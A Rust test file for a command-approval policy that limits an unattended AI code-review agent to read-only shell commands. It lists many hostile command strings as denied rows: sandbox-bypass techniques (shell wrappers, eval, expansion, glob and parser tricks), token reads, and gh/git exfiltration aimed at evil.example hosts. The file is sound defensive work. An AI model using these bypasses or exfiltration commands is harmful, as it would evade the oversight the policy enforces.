//! The Perri run policy: "no GitHub write from the run".
//!
//! Every Bash call of the hidden `perri-run` session reaches the approval
//! broker, which hands it to `nostromo::perri_run::decide`. These tables pin
//! the policy from the outside: a command line in, a verdict (and, where the
//! plan names one, the reason) out. They say nothing about how the command is
//! parsed.
//!
//! Plan rules being enforced:
//! - any tool other than Bash: `tool_not_allowed`;
//! - a command that does not parse whole (or carries a here-doc): `unparsed`;
//! - any `$`, backtick, `<(` or `>(` anywhere, even quoted: `expansion`;
//! - any output redirection except to `/dev/null`: `redirect`;
//! - otherwise every simple command must be on the read-only table, by bare
//!   name, with only listed flags, and every path a writing git command (or a
//!   `cd`) names inside the scratch directory: else `command_not_allowed`.
//!
//! Each table reports every mismatching row at once, by command line.

use std::path::Path;

use nostromo::perri_run::policy::POLICY_WINDOW;
use nostromo::perri_run::{decide, decide_bash, deny_message, DenyCounter, DenyWhy, RunVerdict};
use serde_json::json;

/// The run's scratch directory (its working directory). `<scratch>` in a row
/// stands for it.
const SCRATCH: &str = "/private/tmp/nostromo-perri-run-abc";

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Want {
    Allow,
    Deny(DenyWhy),
    /// Denied; the plan does not pin which reason.
    AnyDeny,
}

const ALLOW: Want = Want::Allow;
const CNA: Want = Want::Deny(DenyWhy::CommandNotAllowed);
const EXP: Want = Want::Deny(DenyWhy::Expansion);
const RED: Want = Want::Deny(DenyWhy::Redirect);
const UNP: Want = Want::Deny(DenyWhy::Unparsed);
const ANY: Want = Want::AnyDeny;

fn expand(row: &str) -> String {
    row.replace("<scratch>", SCRATCH)
}

fn matches(want: Want, got: RunVerdict) -> bool {
    match (want, got) {
        (Want::Allow, RunVerdict::Allow) => true,
        (Want::Deny(w), RunVerdict::Deny(g)) => w == g,
        (Want::AnyDeny, RunVerdict::Deny(_)) => true,
        _ => false,
    }
}

/// Run every row through `decide_bash` and through `decide("Bash", ..)` (the
/// broker's entry point) and fail once, listing every row that disagreed.
#[track_caller]
fn check(table: &str, rows: &[(&str, Want)]) {
    let scratch = Path::new(SCRATCH);
    let mut failures = Vec::new();
    for (row, want) in rows {
        let command = expand(row);
        let got = decide_bash(&command, scratch);
        if !matches(*want, got) {
            failures.push(format!("  {command:?}\n      want {want:?}, got {got:?}"));
            continue;
        }
        let via_tool = decide(
            "Bash",
            &json!({ "command": command, "description": "row" }),
            scratch,
        );
        if via_tool != got {
            failures.push(format!(
                "  {command:?}\n      decide(\"Bash\") said {via_tool:?} but decide_bash said {got:?}"
            ));
        }
    }
    assert!(
        failures.is_empty(),
        "{table}: {} of {} rows wrong:\n{}",
        failures.len(),
        rows.len(),
        failures.join("\n")
    );
}

// ── GitHub writes: the reason the policy exists ──────────────────────────────

const GITHUB_WRITES: &[(&str, Want)] = &[
    ("gh pr review 1 --approve", CNA),
    ("gh pr review 1 --request-changes -b x", CNA),
    ("gh pr merge 1", CNA),
    ("gh pr comment 1 -b x", CNA),
    ("gh pr edit 1 --add-label x", CNA),
    ("gh pr close 1", CNA),
    ("gh pr ready 1", CNA),
    ("gh pr create", CNA),
    ("gh pr checkout 1", CNA),
    ("gh run rerun 9 --failed", CNA),
    ("gh run cancel 9", CNA),
    ("gh run download 9", CNA),
    ("gh workflow run x", CNA),
    ("gh issue comment 1 -b x", CNA),
    ("gh release create v1", CNA),
    ("gh repo clone o/r", CNA),
    ("gh alias set x 'pr review'", CNA),
    ("gh extension install x", CNA),
    ("gh auth token", CNA),
    ("gh auth status --show-token", CNA),
    ("gh auth status -t", CNA),
    ("gh pr view 1 --web", CNA),
    ("gh", CNA),
    ("gh pr", CNA),
    // gh api: GET only, no fields, no input, never GraphQL, never a full URL.
    ("gh api repos/o/r/pulls/1/reviews -X POST --input f", CNA),
    ("gh api -XPOST repos/o/r/pulls/1/reviews", CNA),
    ("gh api --method=post repos/o/r/x", CNA),
    ("gh api --method PUT repos/o/r/x", CNA),
    ("gh api --method=GET -XPOST repos/o/r/x", CNA),
    ("gh api --method GET --method POST repos/o/r", CNA),
    ("gh api repos/o/r --jq . --method=DELETE", CNA),
    ("gh api repos/o/r -X", CNA),
    ("gh api repos/o/r/pulls/1/reviews -f event=APPROVE", CNA),
    ("gh api repos/o/r -F a=b", CNA),
    ("gh api repos/o/r --raw-field a=b", CNA),
    ("gh api repos/o/r --field a=b", CNA),
    ("gh api repos/o/r --input=f", CNA),
    ("gh api graphql -f query=x", CNA),
    ("gh api graphql", CNA),
    ("gh api /graphql", CNA),
    ("gh api GraphQL", CNA),
    ("gh api 'graphql?query=x'", CNA),
    ("gh api https://evil.example/x", CNA),
    ("gh api repos/o/r --hostname evil.example", CNA),
    ("gh api repos/o/r -H 'X-HTTP-Method-Override: POST'", CNA),
    (
        "gh api -H 'Accept: x' -H 'Authorization: token y' repos/o/r",
        CNA,
    ),
    ("gh api repos/o/r/a repos/o/r/b", CNA),
    ("gh api", CNA),
    ("curl -X POST https://api.github.com/x", CNA),
    ("curl https://api.github.com/x", CNA),
    ("wget x", CNA),
    ("nc host 1", CNA),
    ("ssh host", CNA),
    // The posting scripts, by path or by bare name.
    ("~/.claude/lib/perri-post-review.sh 1 o/r /tmp/x.json", CNA),
    ("~/.claude/lib/perri-prep-post.sh d o/r 1", CNA),
    ("perri-post-review.sh 1 o/r /tmp/x.json", CNA),
];

#[test]
fn every_github_write_and_every_network_tool_is_denied() {
    check("github writes", GITHUB_WRITES);
}

// ── ways around the table ─────────────────────────────────────────────────────

const BYPASSES: &[(&str, Want)] = &[
    // Shells, eval and friends run text the table never saw.
    ("bash -c 'gh pr review 1 --approve'", CNA),
    ("sh -c 'true'", CNA),
    ("zsh x.sh", CNA),
    (r#"eval "gh pr review 1""#, CNA),
    ("source x", CNA),
    (". x", CNA),
    ("exec gh pr view 1", CNA),
    ("sudo gh pr view 1", CNA),
    ("command gh pr review 1", CNA),
    ("xargs gh pr review", CNA),
    ("env GH_TOKEN=x gh pr view 1", CNA),
    ("GH_HOST=x gh pr view 1", CNA),
    // Not by bare name.
    ("/usr/bin/gh pr review 1", CNA),
    ("/usr/bin/gh pr view 1", CNA),
    ("./gh pr view 1", CNA),
    // Expansion of any kind, anywhere, even quoted.
    ("$(echo gh) pr review 1", EXP),
    ("`which gh` pr review", EXP),
    ("gh pr view 1 --repo $REPO", EXP),
    (r#"gh api "repos/o/r/${x}""#, EXP),
    (r"echo $'\x41'", EXP),
    ("echo 'cost $5'", EXP),
    ("cat <(gh pr view 1)", EXP),
    ("gh pr view 1 > >(cat)", EXP),
    // Brace expansion and leading globs can build a flag.
    ("gh pr view {1,--web}", CNA),
    ("rg -n foo *", CNA),
    ("cat ?", CNA),
    // Every command of a list, pipeline, group or subshell counts.
    ("gh pr view 1 && gh pr review 1", CNA),
    ("gh pr view 1; gh pr merge 1", CNA),
    ("gh pr view 1 || gh pr merge 1", CNA),
    ("gh pr view 1 & gh pr merge 1", CNA),
    ("gh pr view 1\ngh pr review 1", CNA),
    ("gh pr view 1 | xargs gh pr review", CNA),
    ("(gh pr review 1)", CNA),
    ("{ gh pr view 1; gh pr review 1; }", CNA),
    // Line continuations are removed before the table is consulted.
    ("gh pr \\\nreview 1", CNA),
    ("gh pr view 1 \\\n--web", CNA),
    // Not whole: unparsed.
    ("gh pr view 'unterminated", UNP),
    ("gh pr view \"unterminated", UNP),
    ("", UNP),
    // Here-docs are never allowed.
    ("cat <<EOF\nhello\nEOF", UNP),
    ("cat <<'EOF'\nhello\nEOF", UNP),
    ("cat <<-EOF\n\thello\nEOF", UNP),
    ("gh pr view 1 <<EOF\nx\nEOF", UNP),
    ("cat <<EOF", UNP),
    ("cat <<< hi", ANY),
    // Interpreters.
    ("python3 -c 1", CNA),
    ("node -e 1", CNA),
    ("perl -e 1", CNA),
    ("ruby -e 1", CNA),
    ("osascript -e x", CNA),
    (r#"awk 'BEGIN{system("x")}'"#, CNA),
    // A glob whose first character is not a plain literal expands to any
    // name, including a checked-out file called `--pre=./x.sh`.
    (r#"rg x ""*"#, CNA),
    ("rg x ''*", CNA),
    ("rg -e -*", CNA),
    (r#"find ""*"#, CNA),
    (r"rg x \\*", CNA),
    // A glob that becomes several words defeats an operand count.
    ("uniq a*", CNA),
    ("uniq a?", CNA),
    ("sort a* -o x", CNA),
    ("cd ./w*", CNA),
    ("sed -n 1p a*", CNA),
    // Parser differentials: a line continuation after an escaped backslash,
    // and a `#` the shell would read as a comment start.
    ("gh pr view 1 \\\\\ngh pr review 1", ANY),
    ("cat a 2>&1#; gh pr review 1", ANY),
    ("gh pr view 1 #\ngh pr review 1", ANY),
    // Subshells and zsh glob qualifiers / `=( )`.
    ("ls a*(e:'gh pr review 1':)", ANY),
    ("cat =(gh pr review 1)", ANY),
    ("ls a*(+true)", ANY),
];

#[test]
fn shells_interpreters_expansion_and_compound_forms_cannot_smuggle_a_command_past_the_table() {
    check("bypasses", BYPASSES);
}

// ── writing files ─────────────────────────────────────────────────────────────

const FILE_WRITES: &[(&str, Want)] = &[
    ("echo x > f", RED),
    ("cat a > /tmp/x", RED),
    ("cat a >> b", RED),
    ("cat a >| b", RED),
    ("gh pr view 1 &> out", RED),
    ("echo x > /dev/nullx", RED),
    // `>&word` copies a descriptor only when the word is a number or `-`.
    ("echo x >&1foo", RED),
    ("echo x >&1/.git/config", RED),
    ("echo x >&-foo", RED),
    ("echo x 2>&1x", RED),
    ("echo hi | tee out", CNA),
    ("sed -i s/a/b/ f", CNA),
    ("sed s/a/b/ f", CNA),
    ("sed -n 'w out' f", CNA),
    ("sed -n '1e date' f", CNA),
    ("sed -n '1,20p;w out' f", CNA),
    ("sed -n -e '1p' -e 'w x' f", CNA),
    ("sed -n 1p --in-place f", CNA),
    ("find . -delete", CNA),
    ("find . -exec rm {} ;", CNA),
    ("find . -exec rm '{}' ';'", CNA),
    ("find . -execdir ls ';'", CNA),
    ("find . -ok rm '{}' ';'", CNA),
    ("find . -fprint out", CNA),
    ("find . -fls out", CNA),
    ("sort -o out in", CNA),
    ("sort --output=out in", CNA),
    ("uniq in out", CNA),
    ("rg --pre cat x", CNA),
    ("rg --pre=cat x", CNA),
    ("rg -z x", CNA),
    ("jq --from-file p.jq f", CNA),
    ("tail -f log", CNA),
    ("date -s 2020", CNA),
    ("date --set=2020", CNA),
    ("printf -v x y", CNA),
    ("cd /tmp", CNA),
    ("cd", CNA),
    ("cd ~", CNA),
    ("cd -", CNA),
    ("cd ..", CNA),
    ("cd <scratch>/..", CNA),
    // A sibling whose name merely starts with the scratch name is outside it.
    ("cd /private/tmp/nostromo-perri-run-abcdef", CNA),
    ("cd wt/pr1; cd ..", CNA),
];

#[test]
fn redirections_in_place_edits_and_file_writing_flags_are_denied() {
    check("file writes", FILE_WRITES);
}

// ── git: reads anywhere, writes only into scratch ─────────────────────────────

const GIT_DENIED: &[(&str, Want)] = &[
    ("git push", CNA),
    ("git push origin HEAD", CNA),
    ("git commit -m x", CNA),
    ("git config core.pager x", CNA),
    ("git -c core.pager=sh log", CNA),
    ("git --git-dir=/x log", CNA),
    ("git --work-tree=/x status", CNA),
    ("git --exec-path=/x log", CNA),
    ("git log --output=/tmp/x", CNA),
    ("git diff --output=x", CNA),
    ("git diff --ext-diff", CNA),
    ("git grep --open-files-in-pager=vim x", CNA),
    ("git grep -Ovim x", CNA),
    ("git branch -D x", CNA),
    ("git branch newname", CNA),
    ("git branch --list -D x", CNA),
    ("git -C /tmp/elsewhere fetch", CNA),
    ("git fetch 'ext::sh -c x'", CNA),
    ("git fetch --upload-pack=x origin", CNA),
    (
        "git clone --upload-pack=x https://github.com/o/r <scratch>/r",
        CNA,
    ),
    ("git clone https://github.com/o/r /tmp/outside", CNA),
    ("git clone https://github.com/o/r ~/x", CNA),
    (
        "git clone --separate-git-dir=/tmp/x https://github.com/o/r wt/r",
        CNA,
    ),
    (
        "git clone --recurse-submodules https://github.com/o/r wt/r",
        CNA,
    ),
    ("git worktree add /tmp/outside", CNA),
    ("git worktree add ../escape", CNA),
    ("git worktree add <scratch>/../x", CNA),
    (
        "git worktree add /private/tmp/nostromo-perri-run-abcdef/wt",
        CNA,
    ),
    ("git worktree add -b x wt/pr4", CNA),
    ("git worktree remove /tmp/outside", CNA),
    ("git worktree prune", CNA),
    (
        "git -C /tmp/elsewhere worktree add <scratch>/wt/pr1 abc",
        CNA,
    ),
    ("git reset --hard", CNA),
    ("git checkout main", CNA),
    ("git am x.patch", CNA),
    // Remotes other than https://github.com: scp-style, ssh and other hosts.
    ("git clone myhost:repo wt/x", CNA),
    ("git fetch git@github.com:o/r", CNA),
    ("git clone ssh://github.com/o/r wt/x", CNA),
    ("git clone https://evil.example/x wt/x", CNA),
    ("git clone https://github.com.evil.example/o/r wt/x", CNA),
    // gh reads aimed at another host (an exfiltration channel).
    ("gh pr view 1 --repo evil.example/o/r", CNA),
    ("gh pr view 1 --repo=evil.example/o/r", CNA),
    ("gh pr view 1 -R evil.example/o/r", CNA),
    ("gh pr view 1 -Revil.example/o/r", CNA),
    ("gh pr diff 1 -R git@evil.example:o/r", CNA),
    ("gh pr view https://evil.example/o/r/pull/1", CNA),
    (
        "gh pr checks http://github.com.evil.example/o/r/pull/1",
        CNA,
    ),
    ("gh run view 9 --repo evil.example/o/r", CNA),
    ("gh repo view evil.example/o/r", CNA),
    ("gh repo view https://evil.example/o/r", CNA),
    // A `--` that is a flag's value does not end the flags.
    ("gh pr list --search -- --repo evil.example/o/r", CNA),
    ("gh pr list -S -- -R evil.example/o/r", CNA),
    // A `}` argument is an argument: dropping it would shift `--repo` into
    // `--search`'s value.
    ("gh pr list --search '}' --repo evil.example/o/r", CNA),
    ("gh pr list -S '}' -R evil.example/o/r", CNA),
    // A glob in a gh or git argument could become another host or path.
    ("gh pr view 1 --repo o/r*", CNA),
    ("gh pr view https://github.com/o/r/pull/1?", CNA),
    ("git clone https://github.com/o/r wt/x*", CNA),
    ("git -C wt/p* worktree add wt/x abc", CNA),
    // `cd` that leaves the scratch directory: options, a directory-stack
    // entry, and a bare name CDPATH or a zsh named directory could resolve.
    ("cd -P", CNA),
    ("cd -L", CNA),
    ("cd --", CNA),
    ("cd +1", CNA),
    ("cd", CNA),
    ("cd wt/pr1", CNA),
    ("cd .claude", CNA),
    ("cd -P && git clone https://github.com/o/r x", CNA),
    // A glob that could expand to `..`.
    ("cd ./.[.]", CNA),
    ("cd ./.?", CNA),
    ("cd <scratch>/.?", CNA),
    ("git clone https://github.com/o/r ./.?/x", CNA),
    ("git worktree add ./.[.]/x abc", CNA),
    ("git -C ./.? worktree add wt/x abc", CNA),
    ("git clone https://github.com/o/r -x", CNA),
    ("git clone https://github.com/o/r =x", CNA),
];

#[test]
fn git_writes_global_options_and_paths_outside_scratch_are_denied() {
    check("git denied", GIT_DENIED);
}

// ── what a review needs ───────────────────────────────────────────────────────

const ALLOWED: &[(&str, Want)] = &[
    // gh reads.
    (
        "gh pr view 6463 --repo o/r --json headRefOid -q .headRefOid",
        ALLOW,
    ),
    (
        "gh pr view 1 --repo o/r --json files --jq '.files[].path'",
        ALLOW,
    ),
    ("gh pr diff 1 --repo o/r", ALLOW),
    ("gh pr checks 1 --repo o/r", ALLOW),
    ("gh pr list --repo o/r --json number", ALLOW),
    ("gh run view 9 --log-failed --repo o/r", ALLOW),
    ("gh run list --repo o/r --limit 5", ALLOW),
    ("gh repo view o/r --json name", ALLOW),
    ("gh auth status", ALLOW),
    // gh api GETs.
    (
        "gh api repos/o/r/contents/a.php?ref=0123456789abcdef0123456789abcdef01234567",
        ALLOW,
    ),
    ("gh api repos/o/r/compare/a...b --jq .files", ALLOW),
    ("gh api -X GET repos/o/r/pulls/1/reviews --paginate", ALLOW),
    ("gh api -X get repos/o/r", ALLOW),
    ("gh api -XGET repos/o/r", ALLOW),
    ("gh api /repos/o/r/pulls", ALLOW),
    ("gh api --cache 1h repos/o/r", ALLOW),
    (
        "gh api repos/o/r/pulls/1/files --paginate --jq '.[].filename'",
        ALLOW,
    ),
    (
        "gh api -H 'Accept: application/vnd.github.v3.diff' repos/o/r/pulls/1",
        ALLOW,
    ),
    // git reads.
    ("git log --oneline -20", ALLOW),
    ("git log -1 --format=%H", ALLOW),
    ("git show HEAD --stat", ALLOW),
    ("git diff a...b -- src/x.rs", ALLOW),
    ("git rev-parse HEAD", ALLOW),
    ("git ls-files", ALLOW),
    ("git grep -n foo", ALLOW),
    ("git blame -L 10,20 f.rs", ALLOW),
    ("git cat-file -p HEAD", ALLOW),
    ("git status --short", ALLOW),
    ("git branch --list", ALLOW),
    ("git merge-base a b", ALLOW),
    ("git --no-pager log -1", ALLOW),
    ("git -C <scratch>/wt/pr1 log -1", ALLOW),
    // git writes into scratch.
    ("git fetch origin pull/1/head", ALLOW),
    ("git -C <scratch>/r fetch origin", ALLOW),
    ("git clone https://github.com/o/r", ALLOW),
    ("git clone --depth 1 https://github.com/o/r wt/r", ALLOW),
    (
        "git worktree add <scratch>/wt/pr1 0123456789abcdef0123456789abcdef01234567",
        ALLOW,
    ),
    (
        "git -C <scratch>/r worktree add <scratch>/wt/pr2 abc",
        ALLOW,
    ),
    ("git worktree add --detach wt/pr3 abc", ALLOW),
    ("git worktree list", ALLOW),
    ("git worktree remove <scratch>/wt/pr1", ALLOW),
    ("git worktree remove --force <scratch>/wt/pr1", ALLOW),
    // Text tools.
    ("jq .x f.json", ALLOW),
    ("rg -n foo | head -20", ALLOW),
    ("rg -n 'foo' src | sort | uniq", ALLOW),
    ("grep -rn foo src", ALLOW),
    ("cat a", ALLOW),
    ("cat a 2>/dev/null", ALLOW),
    ("head -50 f", ALLOW),
    ("tail -n 20 f", ALLOW),
    ("sort f | uniq -c", ALLOW),
    ("uniq -c f", ALLOW),
    ("cut -d: -f1 f", ALLOW),
    ("tr a b", ALLOW),
    ("ls -la", ALLOW),
    ("diff a b", ALLOW),
    ("date", ALLOW),
    ("echo done", ALLOW),
    ("printf 'x'", ALLOW),
    (r"printf '%s\n' done", ALLOW),
    ("basename a/b", ALLOW),
    ("dirname a/b", ALLOW),
    ("test -f x", ALLOW),
    ("test -f x && echo yes", ALLOW),
    ("true", ALLOW),
    ("cd ./wt/pr1", ALLOW),
    ("cd <scratch>/wt", ALLOW),
    ("cd ./wt/pr1 && git log -1", ALLOW),
    ("cd .", ALLOW),
    ("{ gh pr view 1; gh pr diff 1; }", ALLOW),
    ("gh pr view 1 -R o/r", ALLOW),
    ("gh pr view 1 --repo=o/r --json title", ALLOW),
    ("gh pr view https://github.com/o/r/pull/1", ALLOW),
    ("gh repo view o/r --json name", ALLOW),
    ("ls src/*.rs", ALLOW),
    ("rg -n foo src/a*", ALLOW),
    ("sed -n '1,20p' f", ALLOW),
    ("sed -n '/fn main/p' f", ALLOW),
    ("sed -n -e '5p' f", ALLOW),
    ("find . -name '*.rs'", ALLOW),
    // Pipelines, /dev/null and descriptor copies.
    ("gh pr diff 1 --repo o/r | wc -l", ALLOW),
    ("gh pr view 1 --repo o/r > /dev/null", ALLOW),
    ("gh pr view 1 --repo o/r 2>&1 | head", ALLOW),
    ("echo x >/dev/null 2>&1", ALLOW),
    ("echo x >&2", ALLOW),
    ("echo x 2>&-", ALLOW),
    // A line continuation inside an allowed command is fine.
    ("gh pr view 1 \\\n  --repo o/r", ALLOW),
];

#[test]
fn the_read_only_commands_a_review_needs_are_allowed() {
    check("allowed", ALLOWED);
}

#[test]
fn the_table_is_broad_enough_to_mean_something() {
    let rows =
        GITHUB_WRITES.len() + BYPASSES.len() + FILE_WRITES.len() + GIT_DENIED.len() + ALLOWED.len();
    assert!(rows >= 60, "only {rows} rows");
}

// ── tools other than Bash ─────────────────────────────────────────────────────

#[test]
fn every_tool_other_than_bash_is_denied_tool_not_allowed() {
    let scratch = Path::new(SCRATCH);
    let cases = [
        ("Write", json!({ "file_path": "x", "content": "y" })),
        (
            "Edit",
            json!({ "file_path": "x", "old_string": "a", "new_string": "b" }),
        ),
        ("MultiEdit", json!({ "file_path": "x", "edits": [] })),
        (
            "NotebookEdit",
            json!({ "notebook_path": "x.ipynb", "new_source": "" }),
        ),
        (
            "WebFetch",
            json!({ "url": "https://example.com", "prompt": "x" }),
        ),
        ("WebSearch", json!({ "query": "x" })),
        ("AskUserQuestion", json!({ "questions": [] })),
        ("ExitPlanMode", json!({ "plan": "x" })),
        ("mcp__nostromo__nostromo_show", json!({})),
        // A Bash-shaped input under another name is still another tool.
        ("bash", json!({ "command": "true" })),
        ("BashOutput", json!({ "command": "true" })),
    ];
    for (tool, input) in cases {
        assert_eq!(
            decide(tool, &input, scratch),
            RunVerdict::Deny(DenyWhy::ToolNotAllowed),
            "{tool}"
        );
    }
}

#[test]
fn a_bash_request_without_a_command_string_is_denied_unparsed() {
    let scratch = Path::new(SCRATCH);
    assert_eq!(
        decide("Bash", &json!({}), scratch),
        RunVerdict::Deny(DenyWhy::Unparsed)
    );
    assert_eq!(
        decide("Bash", &json!({ "command": 5 }), scratch),
        RunVerdict::Deny(DenyWhy::Unparsed)
    );
    assert_eq!(
        decide("Bash", &json!({ "command": null }), scratch),
        RunVerdict::Deny(DenyWhy::Unparsed)
    );
}

#[test]
fn an_allowed_bash_command_is_allowed_through_the_tool_entry_point() {
    assert_eq!(
        decide(
            "Bash",
            &json!({ "command": "gh pr view 1 --repo o/r", "description": "view" }),
            Path::new(SCRATCH)
        ),
        RunVerdict::Allow
    );
}

// ── what the model is told, and what the audit says ───────────────────────────

#[test]
fn the_deny_message_names_the_reason_and_says_never_post() {
    assert_eq!(
        deny_message(DenyWhy::CommandNotAllowed),
        "Not allowed in an unattended Perri review run (command_not_allowed). Use read-only commands; never post to GitHub."
    );
    for (why, code) in [
        (DenyWhy::ToolNotAllowed, "tool_not_allowed"),
        (DenyWhy::Unparsed, "unparsed"),
        (DenyWhy::Expansion, "expansion"),
        (DenyWhy::Redirect, "redirect"),
        (DenyWhy::CommandNotAllowed, "command_not_allowed"),
    ] {
        assert_eq!(
            deny_message(why),
            format!(
                "Not allowed in an unattended Perri review run ({code}). Use read-only commands; never post to GitHub."
            ),
            "{why:?}"
        );
    }
}

#[test]
fn the_policy_answers_under_its_own_window_name() {
    assert_eq!(POLICY_WINDOW, "perri-run-policy");
}

#[test]
fn the_deny_counter_counts_each_noted_denial() {
    let counter = DenyCounter::default();
    assert_eq!(counter.total(), 0);
    counter.note();
    counter.note();
    assert_eq!(counter.total(), 2);
}
